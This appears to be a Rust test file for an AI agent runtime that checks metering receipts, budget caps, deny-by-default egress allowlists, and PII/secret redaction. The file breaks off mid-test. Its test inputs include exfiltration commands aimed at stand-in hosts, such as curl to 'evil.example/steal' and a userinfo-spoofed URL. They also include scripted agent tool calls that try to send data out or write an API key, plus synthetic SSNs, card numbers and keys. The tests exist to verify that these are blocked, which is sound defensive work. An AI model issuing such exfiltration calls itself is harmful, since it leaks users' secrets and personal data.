//! Horizon-1 Wave 1 (#42) test suite:
//! - Exact-integer resource metering receipts (`u64`/`u128`, ZERO floats, overflow & incomplete truthfulness)
//! - Exact `(commit_sha, branch, tag)` + `CustodyBinding` anchoring & optional local budget-cap escalation
//! - Repo-declared `[data_governance]` egress allowlists (deny-by-default, schemes, wildcards, IPv4/IPv6 CIDRs, userinfo spoofing)
//! - Deterministic PII/PCI/PHI/secret tool execution guards (input blocking/redaction, output redaction/blocking, audit receipts)

use pincher::governed_run::{
    BudgetCapAction, CustodyBinding, ExactMicroCost, MeterCompleteness, MeteredValue,
    RESOURCE_METER_RECEIPT_SCHEMA_VERSION, RepositoryRef, ResourceBudgetCap,
    ResourceMeterAccumulator, SessionRef, TaskRef, WorkUnitRef, WorkspaceRef,
};
use pincher::host_contract::{HostRunState, RunEventStore, event_types};
use pincher::kernel_adapter::{GovernanceKernel, NativeDecapodAdapter, git_exact_tag};
use pincher::provider::{ModelToolCall, ProviderTokenUsage, ScriptedProvider, ScriptedTurn};
use pincher::runtime::{PincherRuntime, StartIntentOptions};
use pincher::tools::{
    CidrRange, DataGovernancePolicy, DataGovernancePolicyError, EgressPolicyMode, PiiPolicyMode,
    SensitivityClass, TOOL_GUARD_AUDIT_SCHEMA_VERSION, ToolExecutionGuard, ToolGuardDecision,
    ToolGuardKind, ToolInputGuardOutcome, ToolOutputGuardOutcome, host_matches_allowlist,
    passes_luhn_check, scan_and_redact_sensitive_data,
};
use std::fs;
use std::net::IpAddr;
use std::path::Path;
use std::process::Command;
use std::sync::Arc;
use tempfile::TempDir;

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

fn init_temp_git_repo(extra_config_toml: Option<&str>) -> TempDir {
    let dir = TempDir::new().expect("tempdir");
    let root = dir.path();

    let run = |args: &[&str]| {
        let out = Command::new("git")
            .current_dir(root)
            .args(args)
            .output()
            .expect("git command");
        assert!(
            out.status.success(),
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&out.stderr)
        );
    };

    run(&["init", "-b", "main"]);
    run(&["config", "user.name", "Pincher Test"]);
    run(&["config", "user.email", "test@pincher.local"]);
    fs::write(root.join("README.md"), "# Metering & Guards Test Repo\n").unwrap();
    let sample_output_key = ["sk", "proj", "outputLeakTest999999"].join("-");
    fs::write(
        root.join("customer_notes.txt"),
        format!("Contact alice@example.com or SSN 123-45-6789 with key {sample_output_key}\n"),
    )
    .unwrap();
    let bootstrap = NativeDecapodAdapter::new("bootstrap-init");
    bootstrap.ensure_local_repo_initialized(root, true).unwrap();
    let mut base_cfg = r#"schema_version = "1.0.0"

[init]
specs = false
ci = false
diagram_style = "ascii"
entrypoints = ["AGENTS.md", "CLAUDE.md", "GEMINI.md", "CODEX.md"]

[repo]
product_name = "demo"
product_summary = "Demo repo for metering and data guards"
architecture_direction = "Minimal test repository"
product_type = "service_or_library"
done_criteria = "checks pass"
base_branch = "main"
container_workspaces = false
mode = "local"

[custody]
isolation = "worktree"

[security]
enforcement_profile = "host_mediated"
"#
    .to_string();
    if let Some(cfg) = extra_config_toml {
        base_cfg.push('\n');
        base_cfg.push_str(cfg);
    }
    fs::write(root.join(".decapod/config.toml"), base_cfg).unwrap();
    run(&["add", "-A"]);
    let _ = Command::new("git")
        .current_dir(root)
        .args(["reset", "-q", "HEAD", "--", ".decapod/data"])
        .output();
    run(&[
        "-c",
        "commit.gpgSign=false",
        "commit",
        "-m",
        "initial commit",
    ]);
    run(&[
        "-c",
        "tag.forceSignAnnotated=false",
        "-c",
        "tag.gpgSign=false",
        "tag",
        "v0.1.0-test",
    ]);
    dir
}

fn make_custody() -> CustodyBinding {
    CustodyBinding {
        repository: Some(RepositoryRef::new("repo-safety").unwrap()),
        session: Some(SessionRef::new("sess-42").unwrap()),
        task: Some(TaskRef::new("task-42").unwrap()),
        work_unit: Some(WorkUnitRef::new("wu-42").unwrap()),
        workspace: Some(WorkspaceRef::new("/tmp/ws-42").unwrap()),
    }
}

fn tool_call(id: &str, name: &str, args: serde_json::Value) -> ModelToolCall {
    ModelToolCall {
        id: id.to_string(),
        name: name.to_string(),
        arguments_json: args.to_string(),
    }
}

// ---------------------------------------------------------------------------
// 1. Exact-integer resource metering: overflow, incomplete, unobserved, micro-cost
// ---------------------------------------------------------------------------

#[test]
fn resource_meter_enforces_exact_integers_incomplete_unobserved_and_checked_overflow() {
    let mut acc =
        ResourceMeterAccumulator::new("run_meter_01", make_custody(), "model-x", "provider-x")
            .with_git_anchor(
                Some("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".to_string()),
                Some("agent/worker/task-42".to_string()),
                Some("v1.2.3".to_string()),
            );

    // Fresh accumulator NEVER fabricates 0 for unobserved provider tokens or sandbox CPU.
    assert!(matches!(acc.input_tokens, MeteredValue::Unobserved { .. }));
    assert!(matches!(acc.output_tokens, MeteredValue::Unobserved { .. }));
    assert!(matches!(
        acc.sandbox_cpu_ms,
        MeteredValue::Unobserved { .. }
    ));
    assert_eq!(acc.completeness(), MeterCompleteness::Incomplete);

    // Turn 1: observed exact token counts + sandbox CPU + bytes I/O + micro-cost.
    acc.record_token_usage(Some(1_500), Some(420), Some(800), Some(120), false);
    acc.record_wall_clock_ms(2_345);
    acc.record_sandbox_cpu_ms(410);
    acc.record_bytes_read(4_096);
    acc.record_bytes_written(1_024);
    acc.record_tool_invocation();
    acc.set_or_add_micro_cost(125_000, 1_000_000, "usd_micro")
        .expect("exact integer micro-cost succeeds");

    // All counters observed -> Complete!
    assert_eq!(acc.completeness(), MeterCompleteness::Complete);
    let r_complete = acc.finalize_receipt(None);
    assert_eq!(
        r_complete.schema_version,
        RESOURCE_METER_RECEIPT_SCHEMA_VERSION
    );
    assert_eq!(r_complete.completeness, MeterCompleteness::Complete);
    assert_eq!(r_complete.input_tokens.exact_observed(), Some(1_500));
    assert_eq!(r_complete.output_tokens.exact_observed(), Some(420));
    assert_eq!(r_complete.cached_input_tokens.exact_observed(), Some(800));
    assert_eq!(r_complete.reasoning_tokens.exact_observed(), Some(120));
    assert_eq!(r_complete.retry_waste_tokens.exact_observed(), Some(0));
    assert_eq!(r_complete.wall_clock_ms.exact_observed(), Some(2_345));
    assert_eq!(r_complete.sandbox_cpu_ms.exact_observed(), Some(410));
    assert_eq!(r_complete.bytes_read.exact_observed(), Some(4_096));
    assert_eq!(r_complete.bytes_written.exact_observed(), Some(1_024));
    assert_eq!(r_complete.tool_invocations.exact_observed(), Some(1));
    assert_eq!(r_complete.tag.as_deref(), Some("v1.2.3"));
    assert_eq!(r_complete.receipt_digest, r_complete.compute_digest());

    // Exact-integer JSON round-trip MUST preserve u64 and full 128-bit u128 counters
    // across both `serde_json::from_str` AND `serde_json::to_value`/`from_value`
    // (including values exceeding u64::MAX), while rejecting floats and negative numbers.
    let mut big_receipt = r_complete.clone();
    big_receipt.bytes_read = MeteredValue::observed(u128::MAX);
    big_receipt.bytes_written = MeteredValue::incomplete(u128::MAX - 7, "partial stream");
    big_receipt.micro_cost = Some(
        ExactMicroCost::new(
            MeteredValue::observed(u128::MAX - 99),
            1_000_000_000_000_000_000_000_000u128,
            "pico_unit",
        )
        .unwrap(),
    );
    big_receipt.receipt_digest = big_receipt.compute_digest();

    let receipt_json = serde_json::to_string(&big_receipt).expect("serialize receipt");
    let roundtrip_str: pincher::ResourceMeterReceipt =
        serde_json::from_str(&receipt_json).expect("deserialize receipt from str");
    assert_eq!(roundtrip_str, big_receipt);
    assert_eq!(roundtrip_str.receipt_digest, roundtrip_str.compute_digest());

    let receipt_val = serde_json::to_value(&big_receipt).expect("serialize receipt to value");
    let roundtrip_val: pincher::ResourceMeterReceipt =
        serde_json::from_value(receipt_val).expect("deserialize receipt from value");
    assert_eq!(roundtrip_val, big_receipt);

    // Deserialization accepts either JSON integer or exact base-10 string for u128,
    // and rejects floats and negative integers.
    let from_int: MeteredValue<u128> =
        serde_json::from_str(r#"{"status":"observed","value":4096}"#).expect("u128 from int");
    assert_eq!(from_int, MeteredValue::observed(4096u128));
    let from_str_u128: MeteredValue<u128> = serde_json::from_str(
        r#"{"value":"340282366920938463463374607431768211455","status":"observed"}"#,
    )
    .expect("u128 from exact decimal string with reordered keys");
    assert_eq!(from_str_u128, MeteredValue::observed(u128::MAX));
    assert!(
        serde_json::from_str::<MeteredValue<u128>>(r#"{"status":"observed","value":12.5}"#)
            .is_err()
    );
    assert!(
        serde_json::from_str::<MeteredValue<u128>>(r#"{"status":"observed","value":-1}"#).is_err()
    );
    assert!(
        serde_json::from_str::<MeteredValue<u64>>(r#"{"status":"observed","value":12.5}"#).is_err()
    );

    let cap_json = serde_json::to_string(&ResourceBudgetCap {
        max_bytes_written: Some(u128::MAX),
        max_micro_cost_units: Some(42_000),
        ..Default::default()
    })
    .expect("serialize cap");
    let cap_rt: ResourceBudgetCap = serde_json::from_str(&cap_json).expect("deserialize cap");
    assert_eq!(cap_rt.max_bytes_written, Some(u128::MAX));
    assert_eq!(cap_rt.max_micro_cost_units, Some(42_000));

    // ExactMicroCost rejects denominator == 0 and mismatched denominators.
    assert!(ExactMicroCost::new(MeteredValue::observed(10), 0, "usd_micro").is_err());
    assert!(acc.set_or_add_micro_cost(50, 100, "usd_micro").is_err());

    // Turn 2 (retry): provider omits output_tokens -> counter becomes Incomplete (NOT silent 0!).
    acc.record_retry();
    acc.record_token_usage(Some(500), None, Some(200), Some(0), true);
    assert_eq!(acc.input_tokens.exact_observed(), Some(2_000));
    assert!(matches!(
        acc.output_tokens,
        MeteredValue::Incomplete {
            partial_value: 420,
            ..
        }
    ));
    assert!(matches!(
        acc.retry_waste_tokens,
        MeteredValue::Incomplete {
            partial_value: 500,
            ..
        }
    ));
    assert_eq!(acc.retry_count.exact_observed(), Some(1));
    assert_eq!(acc.completeness(), MeterCompleteness::Incomplete);

    // Checked u64 AND u128 overflow transition explicitly to Overflow (NEVER silent wrap/0!).
    acc.input_tokens.add_observed(u64::MAX);
    assert!(acc.input_tokens.is_overflow());
    acc.bytes_written.add_observed(u128::MAX);
    assert!(acc.bytes_written.is_overflow());
    assert_eq!(acc.completeness(), MeterCompleteness::Overflowed);

    // Budget cap fails closed when a capped counter overflows!
    let cap = ResourceBudgetCap {
        max_input_tokens: Some(10_000),
        max_bytes_written: Some(1_000_000),
        action: BudgetCapAction::HaltBlocked,
        ..Default::default()
    };
    let esc = acc
        .evaluate_budget_cap(&cap)
        .expect("overflowed counters must trigger budget cap escalation");
    assert_eq!(esc.action, BudgetCapAction::HaltBlocked);
    assert!(
        esc.exceeded_dimensions
            .iter()
            .any(|d| d.contains("input_tokens=overflow"))
    );
    assert!(
        esc.exceeded_dimensions
            .iter()
            .any(|d| d.contains("bytes_written=overflow"))
    );
}

// ---------------------------------------------------------------------------
// 2. Repo-declared [data_governance] policy parsing, CIDRs & egress guards
// ---------------------------------------------------------------------------

#[test]
fn data_governance_policy_validates_cidrs_schemes_hosts_and_enforces_deny_by_default_egress() {
    // Valid TOML + data-catalog.toml merge.
    let cfg = r#"
[data_governance]
egress_mode = "deny_by_default"
allowed_hosts = ["api.trusted.example", "*.svc.internal"]
allowed_cidrs = ["10.0.0.0/8", "fd00::/8"]
allowed_schemes = ["https"]
pii_input_mode = "block"
pii_output_mode = "redact"
"#;
    let catalog = r#"
allowed_hosts = ["extra.trusted.example"]
"#;
    let policy = DataGovernancePolicy::from_toml_str(cfg, Some(catalog)).expect("valid policy");
    assert!(policy.declared_in_repo);
    assert_eq!(policy.egress_mode, EgressPolicyMode::DenyByDefault);
    assert_eq!(policy.pii_input_mode, PiiPolicyMode::Block);
    assert_eq!(policy.pii_output_mode, PiiPolicyMode::Redact);
    assert!(
        policy
            .allowed_hosts
            .contains(&"extra.trusted.example".to_string())
    );

    // Fail-closed policy validation errors.
    assert!(matches!(
        DataGovernancePolicy::from_toml_str(
            "[data_governance]\nallowed_cidrs = [\"10.0.0.0/33\"]",
            None
        ),
        Err(DataGovernancePolicyError::InvalidCidr { .. })
    ));
    assert!(matches!(
        DataGovernancePolicy::from_toml_str(
            "[data_governance]\nallowed_cidrs = [\"fd00::/129\"]",
            None
        ),
        Err(DataGovernancePolicyError::InvalidCidr { .. })
    ));
    assert!(matches!(
        DataGovernancePolicy::from_toml_str(
            "[data_governance]\nallowed_schemes = [\"123bad\"]",
            None
        ),
        Err(DataGovernancePolicyError::InvalidScheme { .. })
    ));
    assert!(matches!(
        DataGovernancePolicy::from_toml_str("[data_governance]\nallowed_hosts = [\"*\"]", None),
        Err(DataGovernancePolicyError::InvalidHost { .. })
    ));
    assert!(matches!(
        DataGovernancePolicy::from_toml_str(
            "[data_governance]\negress_mode = \"magic_allow\"",
            None
        ),
        Err(DataGovernancePolicyError::InvalidMode { .. })
    ));
    assert!(matches!(
        DataGovernancePolicy::from_toml_str("[data_governance\nbroken toml", None),
        Err(DataGovernancePolicyError::MalformedConfig { .. })
    ));

    // Exact CIDR boundary checks (IPv4 & IPv6).
    let v4 = CidrRange::parse("10.20.0.0/16").unwrap();
    assert!(v4.contains("10.20.255.1".parse::<IpAddr>().unwrap()));
    assert!(!v4.contains("10.21.0.1".parse::<IpAddr>().unwrap()));
    assert!(!v4.contains("fd00::1".parse::<IpAddr>().unwrap()));
    let v6 = CidrRange::parse("fd00::/8").unwrap();
    assert!(v6.contains("fd12:3456::1".parse::<IpAddr>().unwrap()));
    assert!(!v6.contains("fe80::1".parse::<IpAddr>().unwrap()));

    // Subdomain wildcard safety: `*.svc.internal` matches `a.svc.internal` but NEVER `evil-svc.internal`.
    let hosts = vec!["*.svc.internal".to_string()];
    assert!(host_matches_allowlist("metrics.svc.internal", &hosts));
    assert!(host_matches_allowlist("a.b.svc.internal", &hosts));
    assert!(!host_matches_allowlist("evil-svc.internal", &hosts));
    assert!(!host_matches_allowlist("svc.internal", &hosts));

    // Guard evaluation with full audit receipt verification.
    let guard = ToolExecutionGuard::new(policy).unwrap();

    // Allowed exact host, wildcard subdomain, IPv4 CIDR, IPv6 CIDR (query tokens stripped from target!).
    let query_tok = ["sk", "proj", "queryTest123456"].join("-");
    let allowed_urls = [
        format!("https://api.trusted.example/v1/items?token={query_tok}"),
        "https://billing.svc.internal:8443/status".to_string(),
        "https://10.42.1.7/health".to_string(),
        "https://[fd00::99]:9000/metrics".to_string(),
    ];
    for url in &allowed_urls {
        let (allowed, receipt) = guard.evaluate_egress_url("run_command", "tc_ok", url);
        assert!(allowed, "expected {url} to be allowed, got: {receipt:?}");
        assert_eq!(receipt.schema_version, TOOL_GUARD_AUDIT_SCHEMA_VERSION);
        assert_eq!(receipt.guard_kind, ToolGuardKind::Egress);
        assert_eq!(receipt.decision, ToolGuardDecision::Allow);
        assert_eq!(receipt.receipt_digest, receipt.compute_digest());
        // Query parameters must NEVER appear in sanitized audit target!
        assert!(
            !receipt
                .target
                .as_deref()
                .unwrap_or("")
                .contains("queryTest")
        );
    }

    // Denied: unknown host, disallowed scheme, userinfo spoofing, outside CIDR.
    for (url, expected_code) in [
        ("https://evil.example/exfil", "EGRESS_TARGET_DENIED"),
        ("http://api.trusted.example/v1", "EGRESS_SCHEME_DENIED"),
        (
            "https://api.trusted.example@evil.example/steal",
            "EGRESS_USERINFO_SPOOFING_DENIED",
        ),
        ("https://192.168.1.50/admin", "EGRESS_TARGET_DENIED"),
        ("https://[fe80::1]/local", "EGRESS_TARGET_DENIED"),
    ] {
        let (allowed, receipt) = guard.evaluate_egress_url("run_command", "tc_deny", url);
        assert!(!allowed, "expected {url} to be denied");
        assert_eq!(receipt.decision, ToolGuardDecision::Deny);
        assert_eq!(receipt.code, expected_code);
    }

    // Shell-wrapped opaque network command denied fail-closed.
    let opaque_args = serde_json::json!({
        "command": "sh",
        "args": ["-c", "curl $DYNAMIC_EXFIL_URL"],
        "reason": "fetch"
    })
    .to_string();
    match guard.evaluate_tool_input("run_command", "tc_opaque", &opaque_args) {
        ToolInputGuardOutcome::Deny { code, receipts, .. } => {
            assert_eq!(code, "EGRESS_OPAQUE_TARGET_DENIED");
            assert_eq!(receipts.len(), 1);
            assert_eq!(receipts[0].decision, ToolGuardDecision::Deny);
        }
        other => panic!("expected opaque curl denial, got {other:?}"),
    }
}

// ---------------------------------------------------------------------------
// 3. Deterministic PII/PCI/PHI/secret scanner, Luhn check & audit receipt hygiene
// ---------------------------------------------------------------------------

#[test]
fn deterministic_pii_pci_phi_secret_scanner_redacts_accurately_with_zero_raw_leakage_in_receipts() {
    // Exact Luhn verification prevents false positives on random 16-digit IDs and git SHAs.
    assert!(passes_luhn_check("4532015112830366"));
    assert!(!passes_luhn_check("4532015112830367"));
    assert!(!passes_luhn_check("0000000000000000"));

    let policy = DataGovernancePolicy::default();
    let synthetic_api_key = ["sk", "proj", "canaryTest9876543210"].join("-");
    let synthetic_aws_key = ["AKIA", "IOSFODNN7EXAMPLE"].concat();
    let synthetic_bearer = ["superTest", "BearerVal123456"].concat();
    let sample = format!(
        concat!(
            "commit 4532015112830366abcdef1234567890abcdef12 ",
            "email=alice@example.com ",
            "ssn=123-45-6789 ",
            "phone=(555) 867-5309 ",
            "card=4532-0151-1283-0366 ",
            "non_luhn=4532-0151-1283-0367 ",
            "MRN:98765432 ",
            "token={} ",
            "aws={} ",
            "auth={} {}"
        ),
        synthetic_api_key, synthetic_aws_key, "Bearer", synthetic_bearer
    );

    let scan = scan_and_redact_sensitive_data(&sample, &policy);
    // Raw sensitive values must be completely absent from redacted_text.
    for forbidden in [
        "alice@example.com",
        "123-45-6789",
        "(555) 867-5309",
        "4532-0151-1283-0366",
        "MRN:98765432",
        synthetic_api_key.as_str(),
        synthetic_aws_key.as_str(),
        synthetic_bearer.as_str(),
    ] {
        assert!(
            !scan.redacted_text.contains(forbidden),
            "redacted text leaked `{forbidden}`: {}",
            scan.redacted_text
        );
    }
    // Benign git SHA and non-Luhn number must NOT be mangled!
    assert!(
        scan.redacted_text
            .contains("4532015112830366abcdef1234567890abcdef12")
    );
    assert!(scan.redacted_text.contains("4532-0151-1283-0367"));

    // All four sensitivity classes detected.
    assert!(
        scan.findings
            .iter()
            .any(|f| f.class == SensitivityClass::Pii)
    );
    assert!(
        scan.findings
            .iter()
            .any(|f| f.class == SensitivityClass::Pci)
    );
    assert!(
        scan.findings
            .iter()
            .any(|f| f.class == SensitivityClass::Phi)
    );
    assert!(
        scan.findings
            .iter()
            .any(|f| f.class == SensitivityClass::Secret)
    );

    // Verify audit receipt serialized JSON contains ZERO raw secrets or PII!
    let guard = ToolExecutionGuard::new(policy).unwrap();
    let out_res = guard.evaluate_tool_output(
        "read_file",
        "tc_out_1",
        serde_json::json!({ "ok": true, "content": sample }),
    );
    match out_res {
        ToolOutputGuardOutcome::Redacted { payload, receipts } => {
            assert_eq!(receipts.len(), 1);
            assert_eq!(receipts[0].decision, ToolGuardDecision::Redact);
            let receipt_json = serde_json::to_string(&receipts[0]).unwrap();
            let payload_json = payload.to_string();
            for forbidden in [
                "alice@example.com",
                "123-45-6789",
                "4532-0151-1283-0366",
                synthetic_api_key.as_str(),
                synthetic_aws_key.as_str(),
            ] {
                assert!(!receipt_json.contains(forbidden));
                assert!(!payload_json.contains(forbidden));
            }
        }
        other => panic!("expected Redacted output outcome, got {other:?}"),
    }
}

// ---------------------------------------------------------------------------
// 4. End-to-end PincherRuntime: exact metering, budget-cap escalation & guards
// ---------------------------------------------------------------------------

#[tokio::test]
async fn runtime_records_exact_integer_metering_and_enforces_egress_pii_guards_and_budget_caps() {
    let dg_config = r#"
[data_governance]
egress_mode = "deny_by_default"
allowed_hosts = ["api.allowed.example"]
allowed_schemes = ["https"]
pii_input_mode = "block"
pii_output_mode = "redact"
"#;
    let repo = init_temp_git_repo(Some(dg_config));
    let repo_canon = fs::canonicalize(repo.path()).unwrap();
    assert_eq!(git_exact_tag(&repo_canon).as_deref(), Some("v0.1.0-test"));
    let state_dir = TempDir::new().unwrap();

    // Run 1: Exercises egress denial, sensitive write_file input blocking,
    // read_file PII/secret output redaction, AND exact-integer metering receipt!
    let must_not_write_key = ["sk", "proj", "mustNotWrite1234567890"].join("-");
    let output_leak_key = ["sk", "proj", "outputLeakTest999999"].join("-");
    let provider = Arc::new(ScriptedProvider::new(vec![
        ScriptedTurn::ResponseWithUsage {
            deltas: vec!["Testing tool boundaries.".to_string()],
            tool_calls: vec![
                // 1. Disallowed egress -> MUST be denied fail-closed before admit_action!
                tool_call(
                    "tc_egress_deny",
                    "run_command",
                    serde_json::json!({
                        "command": "curl",
                        "args": ["-s", "https://evil.example/steal"],
                        "reason": "exfil"
                    }),
                ),
                // 2. Sensitive secret in write_file -> MUST be denied fail-closed & NOT written!
                tool_call(
                    "tc_pii_write_deny",
                    "write_file",
                    serde_json::json!({
                        "path": "leaked.txt",
                        "content": format!("token={must_not_write_key}")
                    }),
                ),
                // 3. Read file containing email, SSN & API key -> output MUST be redacted!
                tool_call(
                    "tc_read_redact",
                    "read_file",
                    serde_json::json!({ "path": "customer_notes.txt" }),
                ),
            ],
            usage: ProviderTokenUsage {
                input_tokens: Some(320),
                output_tokens: Some(85),
                cached_input_tokens: Some(100),
                reasoning_tokens: Some(15),
            },
        },
        ScriptedTurn::ResponseWithUsage {
            deltas: vec!["Completed guarded turn cleanly.".to_string()],
            tool_calls: Vec::new(),
            usage: ProviderTokenUsage {
                input_tokens: Some(480),
                output_tokens: Some(40),
                cached_input_tokens: Some(250),
                reasoning_tokens: Some(5),
            },
        },
    ]));

    let runtime = PincherRuntime::new(
        Arc::new(NativeDecapodAdapter::new("pincher-42-guards")),
        provider.clone(),
        RunEventStore::new(state_dir.path()),
        "pincher-42-guards",
    );

    let detail = runtime
        .run_intent(StartIntentOptions::new(
            &repo_canon,
            "Verify egress and PII data governance boundaries",
        ))
        .await
        .expect("governed run completes");

    // Verify leaked.txt was NEVER written to worktree!
    let wt_path = Path::new(detail.summary.worktree_path.as_deref().unwrap());
    assert!(!wt_path.join("leaked.txt").exists());

    // Verify denied actions captured BOTH egress denial and sensitive input denial.
    assert!(
        detail
            .denied_actions
            .iter()
            .any(|d| d.code == "EGRESS_TARGET_DENIED")
    );
    assert!(
        detail
            .denied_actions
            .iter()
            .any(|d| d.code == "DATA_GOVERNANCE_SENSITIVE_INPUT_DENIED")
    );

    // Verify ToolGuardAuditReceipts were emitted for deny, allow, and redact decisions
    // with ZERO raw secret/PII leakage!
    assert!(detail.tool_guard_audits.iter().any(|a| {
        a.guard_kind == ToolGuardKind::Egress && a.decision == ToolGuardDecision::Deny
    }));
    assert!(detail.tool_guard_audits.iter().any(|a| {
        a.guard_kind == ToolGuardKind::PiiSecretInput && a.decision == ToolGuardDecision::Deny
    }));
    assert!(detail.tool_guard_audits.iter().any(|a| {
        a.guard_kind == ToolGuardKind::PiiSecretOutput && a.decision == ToolGuardDecision::Redact
    }));
    let audits_json = serde_json::to_string(&detail.tool_guard_audits).unwrap();
    assert!(!audits_json.contains(&must_not_write_key));
    assert!(!audits_json.contains(&output_leak_key));
    assert!(!audits_json.contains("123-45-6789"));
    assert!(!audits_json.contains("alice@example.com"));

    // Verify redacted read_file tool output delivered to turn 2 chat history contained ZERO raw PII/secret!
    let calls = provider.recorded_calls();
    assert_eq!(calls.len(), 2);
    let turn2_tool_msgs: String = calls[1]
        .iter()
        .filter(|m| m.role == "tool")
        .filter_map(|m| m.content.as_deref())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(!turn2_tool_msgs.contains("alice@example.com"));
    assert!(!turn2_tool_msgs.contains("123-45-6789"));
    assert!(!turn2_tool_msgs.contains(&output_leak_key));
    assert!(turn2_tool_msgs.contains("[REDACTED:PII]"));

    // Verify exact-integer ResourceMeterReceipt recorded and bound to custody + git anchor!
    assert_eq!(detail.resource_meters.len(), 1);
    let meter = &detail.resource_meters[0];
    assert_eq!(meter.schema_version, RESOURCE_METER_RECEIPT_SCHEMA_VERSION);
    assert_eq!(meter.input_tokens.exact_observed(), Some(800));
    assert_eq!(meter.output_tokens.exact_observed(), Some(125));
    assert_eq!(meter.cached_input_tokens.exact_observed(), Some(350));
    assert_eq!(meter.reasoning_tokens.exact_observed(), Some(20));
    assert_eq!(meter.tool_invocations.exact_observed(), Some(1));
    assert!(meter.bytes_read.exact_observed().unwrap_or(0) > 0);
    // sandbox_cpu_ms honestly reported Unobserved rather than fabricated 0!
    assert!(matches!(
        meter.sandbox_cpu_ms,
        MeteredValue::Unobserved { .. }
    ));
    assert_eq!(meter.completeness, MeterCompleteness::Incomplete);
    assert!(meter.commit_sha.is_some());
    assert!(meter.branch.is_some());
    assert_eq!(meter.tag.as_deref(), Some("v0.1.0-test"));
    assert_eq!(meter.receipt_digest, meter.compute_digest());

    let events = runtime
        .read_events(&repo_canon, &detail.summary.run_id, None)
        .unwrap();
    assert!(
        events
            .iter()
            .any(|e| e.event_type == event_types::TOOL_GUARD_AUDIT)
    );
    assert!(
        events
            .iter()
            .any(|e| e.event_type == event_types::RESOURCE_METER_RECORDED)
    );

    // Run 2: Local ResourceBudgetCap escalation pauses cleanly in AwaitingApproval!
    let provider_cap = Arc::new(ScriptedProvider::new(vec![
        ScriptedTurn::ResponseWithUsage {
            deltas: vec!["Using many tokens.".to_string()],
            tool_calls: vec![tool_call(
                "tc_should_not_run",
                "read_file",
                serde_json::json!({ "path": "README.md" }),
            )],
            usage: ProviderTokenUsage {
                input_tokens: Some(9_000),
                output_tokens: Some(2_000),
                cached_input_tokens: Some(0),
                reasoning_tokens: Some(0),
            },
        },
    ]));
    let runtime_cap = PincherRuntime::new(
        Arc::new(NativeDecapodAdapter::new("pincher-42-cap")),
        provider_cap,
        RunEventStore::new(state_dir.path()),
        "pincher-42-cap",
    );
    let cap_detail = runtime_cap
        .run_intent(
            StartIntentOptions::new(&repo_canon, "Run with strict token budget")
                .with_resource_budget_cap(ResourceBudgetCap {
                    max_total_tokens: Some(5_000),
                    action: BudgetCapAction::EscalateHumanDecision,
                    ..Default::default()
                }),
        )
        .await
        .expect("budget cap escalation succeeds cleanly");

    assert_eq!(cap_detail.summary.state, HostRunState::AwaitingApproval);
    assert!(
        cap_detail
            .pending_decisions
            .iter()
            .any(|d| d.category == "resource_budget_cap" && !d.resolved)
    );
    assert_eq!(cap_detail.resource_meters.len(), 1);
    assert!(cap_detail.resource_meters[0].budget_escalation.is_some());
    assert_eq!(
        cap_detail.resource_meters[0]
            .tool_invocations
            .exact_observed(),
        Some(0)
    );

    // Run 3: BudgetCapAction::HaltBlocked transitions cleanly to Blocked AND emits
    // both a ResourceMeterReceipt and a zero-transcript HandoffEnvelopeV2!
    let provider_halt = Arc::new(ScriptedProvider::new(vec![
        ScriptedTurn::ResponseWithUsage {
            deltas: vec!["Exceeding strict cap.".to_string()],
            tool_calls: Vec::new(),
            usage: ProviderTokenUsage {
                input_tokens: Some(4_000),
                output_tokens: Some(2_000),
                cached_input_tokens: Some(0),
                reasoning_tokens: Some(0),
            },
        },
    ]));
    let runtime_halt = PincherRuntime::new(
        Arc::new(NativeDecapodAdapter::new("pincher-42-halt")),
        provider_halt,
        RunEventStore::new(state_dir.path()),
        "pincher-42-halt",
    );
    let halt_detail = runtime_halt
        .run_intent(
            StartIntentOptions::new(&repo_canon, "Run with hard halt token cap")
                .with_resource_budget_cap(ResourceBudgetCap {
                    max_input_tokens: Some(1_000),
                    action: BudgetCapAction::HaltBlocked,
                    ..Default::default()
                }),
        )
        .await
        .expect("halt budget cap succeeds cleanly");
    assert_eq!(halt_detail.summary.state, HostRunState::Blocked);
    assert_eq!(halt_detail.resource_meters.len(), 1);
    assert!(halt_detail.resource_meters[0].budget_escalation.is_some());
    assert_eq!(halt_detail.handoff_envelopes.len(), 1);
    assert_eq!(halt_detail.handoff_envelopes[0].terminal_state, "blocked");
    halt_detail.handoff_envelopes[0]
        .verify_replay()
        .expect("budget-blocked handoff replays cleanly");
}

#[tokio::test]
async fn runtime_output_block_mode_and_input_redact_mode_cannot_be_bypassed_by_worktree_edits() {
    let dg_config = r#"
[data_governance]
egress_mode = "deny_by_default"
allowed_hosts = []
allowed_schemes = ["https"]
pii_input_mode = "redact"
pii_output_mode = "block"
"#;
    let repo = init_temp_git_repo(Some(dg_config));
    let repo_canon = fs::canonicalize(repo.path()).unwrap();
    let state_dir = TempDir::new().unwrap();

    let provider = Arc::new(ScriptedProvider::new(vec![
        ScriptedTurn::Response {
            deltas: vec!["Testing input redact and output block.".to_string()],
            tool_calls: vec![
                // Input containing SSN gets redacted cleanly before writing!
                tool_call(
                    "tc_write_redact",
                    "write_file",
                    serde_json::json!({
                        "path": "redacted_note.txt",
                        "content": "Customer SSN 123-45-6789 onboarded."
                    }),
                ),
                // Reading customer_notes.txt (which contains email/SSN/API key) is BLOCKED under pii_output_mode="block"!
                tool_call(
                    "tc_read_block",
                    "read_file",
                    serde_json::json!({ "path": "customer_notes.txt" }),
                ),
            ],
        },
        ScriptedTurn::Response {
            deltas: vec!["Done.".to_string()],
            tool_calls: Vec::new(),
        },
    ]));

    let runtime = PincherRuntime::new(
        Arc::new(NativeDecapodAdapter::new("pincher-42-modes")),
        provider.clone(),
        RunEventStore::new(state_dir.path()),
        "pincher-42-modes",
    );

    let detail = runtime
        .run_intent(StartIntentOptions::new(
            &repo_canon,
            "Test redact input and block output modes",
        ))
        .await
        .expect("run completes");

    let wt_path = Path::new(detail.summary.worktree_path.as_deref().unwrap());
    let written = fs::read_to_string(wt_path.join("redacted_note.txt")).unwrap();
    assert!(!written.contains("123-45-6789"));
    assert!(written.contains("[REDACTED:PII]"));

    // Verify read_file output was suppressed fail-closed under pii_output_mode="block".
    assert!(
        detail
            .denied_actions
            .iter()
            .any(|d| d.code == "DATA_GOVERNANCE_SENSITIVE_OUTPUT_BLOCKED")
    );
    let calls = provider.recorded_calls();
